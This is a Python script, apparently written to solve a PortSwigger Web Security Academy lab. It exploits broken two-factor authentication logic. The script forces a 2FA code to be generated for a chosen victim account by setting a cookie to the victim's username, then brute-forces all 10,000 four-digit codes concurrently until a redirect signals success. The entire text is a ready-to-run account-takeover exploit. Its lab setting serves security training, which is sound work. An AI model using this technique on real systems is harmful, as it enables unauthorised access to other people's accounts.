import requests
from concurrent.futures import ThreadPoolExecutor
import threading

LAB_URL = input("Lab URL (e.g. https://xxxx.web-security-academy.net): ").strip()
SESSION_COOKIE = input("Your session cookie value: ").strip()
VICTIM = input("Victim username [carlos]: ").strip() or "carlos"
MAX_WORKERS = input("Max concurrent workers [25]: ").strip()
MAX_WORKERS = int(MAX_WORKERS) if MAX_WORKERS else 25

found = threading.Event()
result = {}

def generate_code_for_victim():
    requests.get(f"{LAB_URL}/login2", cookies={"session": SESSION_COOKIE, "verify": VICTIM})
    print(f"[+] 2FA code generated for {VICTIM}")

def try_code(code):
    if found.is_set():
        return
    mfa_code = f"{code:04d}"
    r = requests.post(
        f"{LAB_URL}/login2",
        cookies={"session": SESSION_COOKIE, "verify": VICTIM},
        data={"mfa-code": mfa_code},
        allow_redirects=False
    )
    if r.status_code == 302:
        found.set()
        result["code"] = mfa_code
        print(f"\n[✓] Valid code found: {mfa_code}")

def brute_force():
    print("[+] Starting concurrent brute-force...")
    with ThreadPoolExecutor(max_workers=MAX_WORKERS) as pool:
        pool.map(try_code, range(10000))
    print(f"[✓] mfa-code={result['code']}" if "code" in result else "[-] Not found")

if __name__ == "__main__":
    generate_code_for_victim()
    brute_force()
